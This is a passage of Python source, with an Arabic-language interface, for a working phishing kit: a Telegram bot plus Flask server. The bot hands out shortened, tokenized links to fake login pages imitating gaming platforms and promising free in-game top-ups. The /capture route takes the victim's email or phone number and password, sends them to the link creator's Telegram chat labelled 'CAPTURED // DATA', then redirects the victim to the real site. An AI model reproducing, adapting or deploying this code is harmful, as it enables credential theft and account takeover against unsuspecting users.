        kb.add(InlineKeyboardButton("🖼️ تغيير صورة إندكس", callback_data="picklogo_menu"))
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)


@bot.callback_query_handler(func=lambda call: call.data == "picklogo_menu")
def callback_pick_logo_menu(call):
    if call.message.chat.id != YOUR_ID and BOT_MODE != "open":
        bot.answer_callback_query(call.id, "⛔ غير متاح حالياً.")
        return

    bot.answer_callback_query(call.id, "🖼️ اختر الإندكس لتغيير صورته")
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("🔥 صورة فري فاير", callback_data="setlogo_freefire"),
        InlineKeyboardButton("🎯 صورة ببجي", callback_data="setlogo_pubg"),
        InlineKeyboardButton("🎲 صورة يلا لودو", callback_data="setlogo_yallaludo"),
        InlineKeyboardButton("🎱 صورة 8Ball Pool بلياردو", callback_data="setlogo_billiards")
    )
    bot.send_message(
        call.message.chat.id,
        "🖼️ <b>اختر الإندكس الذي تريد تغيير صورته:</b>",
        parse_mode="HTML",
        reply_markup=kb
    )


@bot.callback_query_handler(func=lambda call: call.data.startswith("setlogo_"))
def callback_set_logo_target(call):
    if call.message.chat.id != YOUR_ID and BOT_MODE != "open":
        bot.answer_callback_query(call.id, "⛔ غير متاح حالياً.")
        return

    _, _, indexes, _ = get_runtime_data()
    idx_key = call.data.replace("setlogo_", "")
    if idx_key not in indexes:
        bot.answer_callback_query(call.id, "❌ إندكس غير معروف.")
        return

    PENDING_LOGO_CHANGE[call.message.chat.id] = idx_key
    info = indexes[idx_key]
    bot.answer_callback_query(call.id, "✅ جاهز لاستقبال الصورة")
    bot.send_message(
        call.message.chat.id,
        f"🖼️ <b>تغيير صورة {info['emoji']} {info['name']}</b>\n\n"
        f"أرسل الآن <b>الصورة مباشرة</b> في الرسالة التالية (أو أرسل رابط صورة مباشر يبدأ بـ <code>https://</code>).",
        parse_mode="HTML"
    )


@bot.message_handler(content_types=["photo"])
def handle_photo_for_index(m):
    if m.chat.id != YOUR_ID and BOT_MODE != "open":
        return

    cfg, platforms, indexes, _ = get_runtime_data()
    pending_admin = PENDING_ADMIN_EDIT.get(m.chat.id)
    idx_key = PENDING_LOGO_CHANGE.get(m.chat.id)

    if not pending_admin and (not idx_key or idx_key not in indexes):
        return

    try:
        saved_value, is_hosted_url = resolve_uploaded_logo(m.photo)

        if pending_admin:
            action = pending_admin.get("action")
            target = pending_admin.get("target")
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)

            if action == "welcome_photo":
                cfg["photo_url"] = saved_value
                save_bot_config(cfg)
                extra = f"\n📌 رابط مباشر: <code>{saved_value}</code>" if is_hosted_url else ""
                bot.send_message(m.chat.id, f"✅ تم تحديث <b>الصورة الترحيبية</b> بنجاح!{extra}", parse_mode="HTML")
                return

            if action == "index_logo" and target in indexes:
                cfg["indexes"][target]["logo"] = saved_value
                save_bot_config(cfg)
                info = indexes[target]
                extra = (
                    f"\n\n📌 رابط الصورة الدائم (يمكنك وضعه داخل <code>DEFAULT_INDEXES[\"{target}\"][\"logo\"]</code> في الكود):\n"
                    f"<code>{saved_value}</code>"
                ) if is_hosted_url else ""
                bot.send_message(
                    m.chat.id,
                    f"✅ تم تحديث صورة <b>{info['emoji']} {info['name']}</b> بنجاح!{extra}",
                    parse_mode="HTML"
                )
                return

            if action == "platform_logo" and target in platforms:
                cfg["platforms"][target]["logo"] = saved_value
                save_bot_config(cfg)
                info = platforms[target]
                extra = f"\n📌 رابط مباشر: <code>{saved_value}</code>" if is_hosted_url else ""
                bot.send_message(
                    m.chat.id,
                    f"✅ تم تحديث شعار <b>{info['emoji']} {info['name']}</b> بنجاح!{extra}",
                    parse_mode="HTML"
                )
                return

        logos = load_custom_logos()
        logos[idx_key] = saved_value
        save_custom_logos(logos)
        cfg["indexes"][idx_key]["logo"] = saved_value
        save_bot_config(cfg)
        PENDING_LOGO_CHANGE.pop(m.chat.id, None)
        info = indexes[idx_key]

        extra_note = ""
        if is_hosted_url:
            extra_note = (
                f"\n\n📌 رابط الصورة الدائم (يمكنك وضعه داخل <code>INDEXES[\"{idx_key}\"][\"logo\"]</code> في الكود لعدم ضياعه أبداً عند إعادة النشر):\n"
                f"<code>{saved_value}</code>"
            )

        bot.send_message(
            m.chat.id,
            f"✅ تم تحديث صورة <b>{info['emoji']} {info['name']}</b> بنجاح!{extra_note}",
            parse_mode="HTML"
        )
    except Exception as e:
        bot.send_message(m.chat.id, f"❌ تعذر حفظ الصورة: <code>{e}</code>", parse_mode="HTML")


@bot.callback_query_handler(func=lambda call: call.data.startswith("genidx_"))
def callback_generate_index(call):
    if call.message.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            bot.answer_callback_query(call.id, "⛔ البوت مغلق.")
            return
        elif BOT_MODE == "maintenance":
            bot.answer_callback_query(call.id, "🚧 البوت في صيانة.")
            return

    _, _, indexes, all_items = get_runtime_data()
    page = call.data.replace("genidx_", "")
    if page not in indexes:
        bot.answer_callback_query(call.id, "❌ غير متوفر.")
        return

    bot.answer_callback_query(call.id, "✅ جاري توليد رابط الإندكس...")
    text, kb = build_link_message(page, call.message.chat.id, all_items=all_items)
    bot.send_message(call.message.chat.id, text, parse_mode="HTML", reply_markup=kb)


@bot.message_handler(func=lambda m: bool(m.text) and (m.chat.id in PENDING_ADMIN_EDIT or m.chat.id in PENDING_LOGO_CHANGE))
def handle_text_logo_url(m):
    cfg, platforms, indexes, _ = get_runtime_data()
    raw_text = m.text.strip()

    if m.chat.id in PENDING_ADMIN_EDIT:
        if m.from_user and m.from_user.id != YOUR_ID:
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            return

        pending = PENDING_ADMIN_EDIT.get(m.chat.id) or {}
        action = pending.get("action")
        target = pending.get("target")

        if action == "welcome_text":
            cfg["caption"] = m.text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم تحديث <b>نص رسالة الترحيب</b> بنجاح!", parse_mode="HTML")
            return

        if action == "welcome_photo":
            if raw_text.startswith("http://") or raw_text.startswith("https://"):
                cfg["photo_url"] = raw_text
                save_bot_config(cfg)
                PENDING_ADMIN_EDIT.pop(m.chat.id, None)
                bot.send_message(m.chat.id, f"✅ تم تحديث <b>الصورة الترحيبية</b>:\n<code>{raw_text}</code>", parse_mode="HTML")
            else:
                bot.send_message(m.chat.id, "⚠️ أرسل <b>صورة</b> مباشرة أو رابط صورة يبدأ بـ <code>https://</code>.", parse_mode="HTML")
            return

        if action == "index_logo" and target in indexes:
            if raw_text.startswith("http://") or raw_text.startswith("https://"):
                cfg["indexes"][target]["logo"] = raw_text
                logos = load_custom_logos()
                logos[target] = raw_text
                save_custom_logos(logos)
                save_bot_config(cfg)
                PENDING_ADMIN_EDIT.pop(m.chat.id, None)
                bot.send_message(m.chat.id, f"✅ تم تحديث صورة <b>{indexes[target]['name']}</b> بنجاح!", parse_mode="HTML")
            else:
                bot.send_message(m.chat.id, "⚠️ أرسل <b>صورة</b> مباشرة أو رابط صورة يبدأ بـ <code>https://</code>.", parse_mode="HTML")
            return

        if action == "platform_logo" and target in platforms:
            if raw_text.startswith("http://") or raw_text.startswith("https://"):
                cfg["platforms"][target]["logo"] = raw_text
                save_bot_config(cfg)
                PENDING_ADMIN_EDIT.pop(m.chat.id, None)
                bot.send_message(m.chat.id, f"✅ تم تحديث شعار <b>{platforms[target]['name']}</b> بنجاح!", parse_mode="HTML")
            else:
                bot.send_message(m.chat.id, "⚠️ أرسل <b>صورة</b> مباشرة أو رابط صورة يبدأ بـ <code>https://</code>.", parse_mode="HTML")
            return

        if action == "index_reward" and target in indexes:
            cfg["indexes"][target]["reward"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث نص المكافأة لـ <b>{indexes[target]['name']}</b>:\n<code>{raw_text}</code>", parse_mode="HTML")
            return

        if action == "index_url" and target in indexes:
            if raw_text.startswith("http://") or raw_text.startswith("https://"):
                cfg["indexes"][target]["real_url"] = raw_text
                save_bot_config(cfg)
                PENDING_ADMIN_EDIT.pop(m.chat.id, None)
                bot.send_message(m.chat.id, f"✅ تم تحديث رابط التحويل لـ <b>{indexes[target]['name']}</b>:\n<code>{raw_text}</code>", parse_mode="HTML")
            else:
                bot.send_message(m.chat.id, "⚠️ أرسل رابطاً صحيحاً يبدأ بـ <code>https://</code>.", parse_mode="HTML")
            return

        if action == "platform_url" and target in platforms:
            if raw_text.startswith("http://") or raw_text.startswith("https://"):
                cfg["platforms"][target]["real_url"] = raw_text
                save_bot_config(cfg)
                PENDING_ADMIN_EDIT.pop(m.chat.id, None)
                bot.send_message(m.chat.id, f"✅ تم تحديث رابط التحويل لـ <b>{platforms[target]['name']}</b>:\n<code>{raw_text}</code>", parse_mode="HTML")
            else:
                bot.send_message(m.chat.id, "⚠️ أرسل رابطاً صحيحاً يبدأ بـ <code>https://</code>.", parse_mode="HTML")
            return

    idx_key = PENDING_LOGO_CHANGE.get(m.chat.id)
    if not idx_key or idx_key not in indexes:
        PENDING_LOGO_CHANGE.pop(m.chat.id, None)
        return

    url = raw_text
    if url.startswith("http://") or url.startswith("https://"):
        logos = load_custom_logos()
        logos[idx_key] = url
        save_custom_logos(logos)
        cfg["indexes"][idx_key]["logo"] = url
        save_bot_config(cfg)
        PENDING_LOGO_CHANGE.pop(m.chat.id, None)
        info = indexes[idx_key]
        bot.send_message(
            m.chat.id,
            f"✅ تم تحديث رابط صورة <b>{info['emoji']} {info['name']}</b> بنجاح!\n"
            f"📌 ضع الرابط داخل <code>INDEXES[\"{idx_key}\"][\"logo\"]</code> في الكود ليبقى ثابتاً بعد إعادة النشر:\n<code>{url}</code>",
            parse_mode="HTML"
        )
    else:
        bot.send_message(
            m.chat.id,
            "⚠️ أرسل <b>صورة</b> مباشرة أو رابط صورة صحيح يبدأ بـ <code>https://</code>.",
            parse_mode="HTML"
        )


@bot.message_handler(func=lambda m: bool(m.text))
def choose_platform(m):
    if m.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            return
        elif BOT_MODE == "maintenance":
            bot.send_message(m.chat.id, "🚧 البوت في وضع الصيانة.")
            return

    _, _, _, all_items = get_runtime_data()
    page = next((key for key, info in all_items.items() if info["name"] in m.text), None)
    if not page:
        return

    text, kb = build_link_message(page, m.chat.id, all_items=all_items)
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)


@bot.callback_query_handler(func=lambda call: call.data.startswith("short_"))
def callback_shorten(call):
    if call.message.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            bot.answer_callback_query(call.id, "⛔ البوت مغلق.")
            return
        elif BOT_MODE == "maintenance":
            bot.answer_callback_query(call.id, "🚧 البوت في صيانة.")
            return

    _, _, _, all_items = get_runtime_data()
    bot.answer_callback_query(call.id, "⏳ جاري الاختصار...")
    page = call.data.replace("short_", "")
    if page not in all_items:
        return

    token = encode_payload(page, call.message.chat.id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    long_link = f"{base_url}/p/{page}?t={token}"
    short_link = shorten_url(long_link)

    new_text = (
        f"💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗦𝗛𝗢𝗥𝗧𝗘𝗡𝗘𝗗 ]</b>\n\n"
        f"{all_items[page]['emoji']} الهدف: <b>{all_items[page]['name']}</b>\n\n"
        f"🔗 <code>{short_link}</code>"
    )
    bot.edit_message_text(
        chat_id=call.message.chat.id,
        message_id=call.message.message_id,
        text=new_text,
        parse_mode="HTML",
        reply_markup=None
    )


# ================= الصفحات =================
@app.route("/")
def home():
    return "OK", 200


@app.route("/p/<platform>")
def show_platform(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items:
        return "Not Found", 404
    info = all_items[platform]
    token = request.args.get("t", "")

    if platform in indexes:
        headline = (
            f"<div style='font-size:15px;font-weight:bold;color:{info['color']};margin-bottom:8px;'>{info['short_name']}</div>"
            f"{info['emoji']} {info['reward']}<br>"
            f"<span style='font-size:15px;opacity:0.95;display:inline-block;margin-top:6px;'>للشحن اضغط تسجيل الدخول</span>"
        )
        btn_text = "تسجيل الدخول"
        badge_html = render_badge_html(platform, info, is_index=True, all_items=all_items, indexes=indexes)
        return f"""<!DOCTYPE html>
<html dir="rtl" lang="ar"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>
body {{
    background: {info['page_bg']};
    font-family: Arial, sans-serif;
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    min-height: 100vh;
    margin: 0;
    padding: 20px;
    box-sizing: border-box;
}}
.box {{
    background: {info['card_bg']};
    border: 2px solid {info['card_border']};
    padding: 36px 28px;
    border-radius: 14px;
    width: 330px;
    max-width: 92vw;
    text-align: center;
    box-shadow: 0 12px 28px rgba(0, 0, 0, 0.45);
}}
.badge-wrap {{
    width: 88px;
    height: 88px;
    margin: 0 auto 18px auto;
    border-radius: 18px;
    display: flex;
    align-items: center;
    justify-content: center;
    overflow: hidden;
}}
.logo {{ width: 82px; height: 82px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: {info['text_color']}; margin-bottom: 26px; line-height: 1.6; }}
button {{
    width: 100%;
    padding: 14px;
    background: {info['color']};
    color: #fff;
    border: none;
    border-radius: 8px;
    font-size: 16px;
    font-weight: bold;
    cursor: pointer;
    box-shadow: 0 4px 12px rgba(0,0,0,0.3);
}}
</style></head>
<body>
<div class="box">
    {badge_html}
    <h2>{headline}</h2>
    <a href="/login/{platform}?t={token}" style="text-decoration:none;">
        <button>{btn_text}</button>
    </a>
</div>
</body></html>"""

    badge_html = render_badge_html(platform, info, is_index=False, all_items=all_items, indexes=indexes)
    return f"""<!DOCTYPE html>
<html dir="rtl" lang="ar"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>
body {{
    background: {info['bg_blur']};
    font-family: Arial, sans-serif;
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    min-height: 100vh;
    margin: 0;
    padding: 20px;
    box-sizing: border-box;
}}
.box {{
    background: rgba(255, 255, 255, 0.14);
    backdrop-filter: blur(18px);
    -webkit-backdrop-filter: blur(18px);
    border: 1px solid rgba(255, 255, 255, 0.35);
    padding: 40px 30px;
    border-radius: 16px;
    width: 330px;
    max-width: 92vw;
    text-align: center;
    box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35);
}}
.badge-wrap {{
    width: 86px;
    height: 86px;
    margin: 0 auto 20px auto;
    border-radius: 20px;
    display: flex;
    align-items: center;
    justify-content: center;
    overflow: hidden;
}}
.logo {{ width: 78px; height: 78px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: #fff; margin-bottom: 28px; line-height: 1.6; text-shadow: 0 1px 4px rgba(0,0,0,0.5); }}
button {{
    width: 100%;
    padding: 14px;
    background: {info['color']};
    color: #fff;
    border: none;
    border-radius: 8px;
    font-size: 16px;
    font-weight: bold;
    cursor: pointer;
    box-shadow: 0 4px 14px rgba(0,0,0,0.25);
}}
</style></head>
<body>
<div class="box">
    {badge_html}
    <h2>{info['emoji']} مرحباً بك، اضغط بالأسفل للمتابعة</h2>
    <a href="/login/{platform}?t={token}" style="text-decoration:none;">
        <button>دخول إلى {info['name']}</button>
    </a>
</div>
</body></html>"""


@app.route("/login/<platform>")
def show_login(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items:
        return "Not Found", 404
    info = all_items[platform]
    token = request.args.get("t", "")

    if platform in indexes:
        top_note = (
            f"<div style='font-size:15px;font-weight:bold;color:{info['color']};margin-bottom:6px;'>{info['short_name']}</div>"
            f"<p style='color:#fff;font-size:14px;margin:0 0 16px 0;font-weight:bold;line-height:1.5;'>"
            f"{info['emoji']} {info['reward']} — للـشحن اضغط تسجيل الدخول"
            f"</p>"
        )
        badge_html = render_badge_html(platform, info, is_index=True, all_items=all_items, indexes=indexes)
        return f"""<!DOCTYPE html>
<html dir="rtl" lang="ar"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>
body {{
    font-family: Arial, sans-serif;
    margin: 0;
    padding: 20px;
    min-height: 100vh;
    width: 100vw;
    display: flex;
    justify-content: center;
    align-items: center;
    overflow-x: hidden;
    background: {info['page_bg']};
    box-sizing: border-box;
}}
.box {{
    background: {info['card_bg']};
    border: 2px solid {info['card_border']};
    padding: 34px 26px;
    border-radius: 14px;
    width: 340px;
    max-width: 92vw;
    text-align: center;
    box-shadow: 0 12px 28px rgba(0, 0, 0, 0.45);
}}
.badge-wrap {{
    width: 80px;
    height: 80px;
    margin: 0 auto 16px auto;
    border-radius: 16px;
    display: flex;
    align-items: center;
    justify-content: center;
    overflow: hidden;
}}
.logo {{ width: 74px; height: 74px; object-fit: cover; border-radius: 12px; }}
input {{
    width: 100%;
    padding: 12px;
    margin-bottom: 10px;
    background: {info['input_bg']};
    color: #fff;
    border: 1px solid {info['input_border']};
    border-radius: 8px;
    box-sizing: border-box;
    outline: none;
}}
input::placeholder {{ color: rgba(255, 255, 255, 0.72); }}
button {{
    width: 100%;
    padding: 13px;
    background: {info['color']};
    color: #fff;
    border: none;
    border-radius: 8px;
    font-weight: bold;
    font-size: 15px;
    cursor: pointer;
    margin-top: 4px;
}}
.msg {{
    color: #ff6b6b;
    font-size: 13px;
    display: none;
    margin-bottom: 10px;
    text-align: right;
    font-weight: bold;
}}
</style></head>
<body>
<div class="box">
    {badge_html}
    {top_note}
    <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
        <input type="password" name="pass" id="pass" placeholder="كلمة المرور" required>
        <button type="submit">تسجيل الدخول</button>
    </form>
</div>
<script>
function validateForm() {{
    var user = document.getElementById("user").value;
    var pass = document.getElementById("pass").value;
    var isValid = true;
    document.getElementById("err_user").style.display = "none";
    document.getElementById("err_pass").style.display = "none";
    var isEmail = user.includes("@");
    var isPhone = /^[0-9]+$/.test(user);
    if (!isEmail && !isPhone) {{
        document.getElementById("err_user").style.display = "block";
        isValid = false;
    }}
    if (pass.length < 8) {{
        document.getElementById("err_pass").style.display = "block";
        isValid = false;
    }}
    return isValid;
}}
</script>
</body></html>"""

    badge_html = render_badge_html(platform, info, is_index=False, all_items=all_items, indexes=indexes)
    return f"""<!DOCTYPE html>
<html dir="rtl" lang="ar"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>
body {{
    font-family: Arial, sans-serif;
    margin: 0;
    padding: 0;
    min-height: 100vh;
    width: 100vw;
    display: flex;
    justify-content: center;
    align-items: center;
    overflow-x: hidden;
    background: #090d16;
    position: relative;
}}
.blur-bg {{
    position: fixed;
    top: -30px;
    left: -30px;
    right: -30px;
    bottom: -30px;
    background: {info['bg_blur']};
    filter: blur(28px);
    -webkit-filter: blur(28px);
    z-index: -2;
    pointer-events: none;
}}
.overlay {{
    position: fixed;
    top: 0;
    left: 0;
    right: 0;
    bottom: 0;
    background: rgba(0, 0, 0, 0.18);
    z-index: -1;
    pointer-events: none;
}}
.box {{
    background: rgba(255, 255, 255, 0.12);
    backdrop-filter: blur(14px);
    -webkit-backdrop-filter: blur(14px);
    border: 1px solid rgba(255, 255, 255, 0.35);
    padding: 36px 28px;
    border-radius: 16px;
    width: 340px;
    max-width: 90vw;
    text-align: center;
    box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35);
    z-index: 1;
    position: relative;
}}
.badge-wrap {{
    width: 78px;
    height: 78px;
    margin: 0 auto 16px auto;
    border-radius: 18px;
    display: flex;
    align-items: center;
    justify-content: center;
    overflow: hidden;
}}
.logo {{ width: 70px; height: 70px; object-fit: cover; border-radius: 12px; }}
input {{
    width: 100%;
    padding: 12px;
    margin-bottom: 10px;
    background: rgba(255, 255, 255, 0.14);
    color: #fff;
    border: 1px solid rgba(255, 255, 255, 0.45);
    border-radius: 8px;
    box-sizing: border-box;
    outline: none;
}}
input::placeholder {{ color: rgba(255, 255, 255, 0.85); }}
button {{
    width: 100%;
    padding: 13px;
    background: {info['color']};
    color: #fff;
    border: none;
    border-radius: 8px;
    font-weight: bold;
    font-size: 15px;
    cursor: pointer;
    margin-top: 4px;
}}
.msg {{
    color: #ff8a8a;
    font-size: 13px;
    display: none;
    margin-bottom: 10px;
    text-align: right;
    font-weight: bold;
    text-shadow: 0 1px 2px rgba(0, 0, 0, 0.6);
}}
</style></head>
<body>
<div class="blur-bg"></div>
<div class="overlay"></div>
<div class="box">
    {badge_html}
    <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
        <input type="password" name="pass" id="pass" placeholder="كلمة المرور" required>
        <button type="submit">تسجيل الدخول</button>
    </form>
</div>
<script>
function validateForm() {{
    var user = document.getElementById("user").value;
    var pass = document.getElementById("pass").value;
    var isValid = true;
    document.getElementById("err_user").style.display = "none";
    document.getElementById("err_pass").style.display = "none";
    var isEmail = user.includes("@");
    var isPhone = /^[0-9]+$/.test(user);
    if (!isEmail && !isPhone) {{
        document.getElementById("err_user").style.display = "block";
        isValid = false;
    }}
    if (pass.length < 8) {{
        document.getElementById("err_pass").style.display = "block";
        isValid = false;
    }}
    return isValid;
}}
</script>
</body></html>"""


@app.route("/capture", methods=["POST"])
def capture():
    _, _, indexes, all_items = get_runtime_data()
    token = request.form.get("t", "")
    user = request.form.get("user", "")
    pwd = request.form.get("pass", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    item_info = all_items.get(page, {})
    label = item_info.get("name", page)
    msg = f"💀 <b>[ 𝗖𝗔𝗣𝗧𝗨𝗥𝗘𝗗 // 𝗗𝗔𝗧𝗔 ]</b>\n\n📱 الهدف: <b>{label}</b>\n📝 المدخل: <code>{user}</code>\n🔑 كلمة المرور: <code>{pwd}</code>"
    target = data.get("chat_id")
    if target:
        try:
            bot.send_message(target, msg, parse_mode="HTML")
        except Exception:
            pass
    real_url = item_info.get("real_url", "https://google.com")
    platform_name = item_info.get("short_name", label)
    done_text = "جاري شحن حسابك وتحويلك إلى" if page in indexes else "جاري تحويلك إلى"
    return f"""<!DOCTYPE html>
<html dir="rtl" lang="ar"><head><meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta http-equiv="refresh" content="3;url={real_url}">
<title>تم تسجيل الدخول</title>
<style>
body {{
    font-family: Arial, sans-serif;
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    height: 100vh;
    margin: 0;
    background: #f9f9f9;
    color: #333;
}}
.success-box {{
    background: #fff;
    padding: 40px;
    border-radius: 10px;
    box-shadow: 0 4px 15px rgba(0, 0, 0, .1);
    text-align: center;
    width: 300px;
}}
.check {{ font-size: 50px; color: #4CAF50; margin-bottom: 20px; }}
h2 {{ margin: 0 0 10px 0; font-size: 22px; }}
p {{ color: #666; font-size: 14px; margin: 0; }}
</style></head>
<body>
<div class="success-box">
    <div class="check">✔</div>
    <h2>تم تسجيل الدخول بنجاح</h2>
    <p>{done_text} {platform_name}...</p>
</div>
</body></html>"""


def start_polling():
    try:
        bot.remove_webhook()
    except Exception:
        pass
    time.sleep(1.5)
    while True:
        try:
            bot.infinity_polling(skip_pending=True, timeout=20, long_polling_timeout=20)
        except Exception as e:
            err_str = str(e)
            print(f"Polling error: {err_str}")
            if "409" in err_str or "Conflict" in err_str:
                time.sleep(5)
            else:
                time.sleep(3)


threading.Thread(target=start_polling, daemon=True).start()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
